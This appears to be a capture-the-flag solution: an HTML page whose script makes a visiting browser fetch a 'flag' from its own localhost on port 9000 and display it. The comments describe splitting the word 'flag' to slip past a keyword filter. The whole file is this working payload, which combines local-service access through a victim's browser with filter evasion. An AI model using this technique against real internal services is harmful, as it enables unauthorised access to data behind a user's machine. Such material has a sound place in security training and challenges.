<!DOCTYPE html>
<html>
<body>
    <div id="result">Waiting for flag...</div>
    <script>
        // The browser visits YOUR site, but fetches the flag from ITS OWN localhost
        // We use a template string or concatenation to avoid the word "flag" 
        // in our own source code just in case the filter checks the external page too.
        const p = "fl" + "ag"; 
        fetch(`http://127.0.0.1:9000/${p}`)
            .then(response => response.text())
            .then(data => {
                document.getElementById('result').innerText = data;
            })
            .catch(err => {
                document.getElementById('result').innerText = "Error: " + err;
            });
    </script>
</body>
</html>
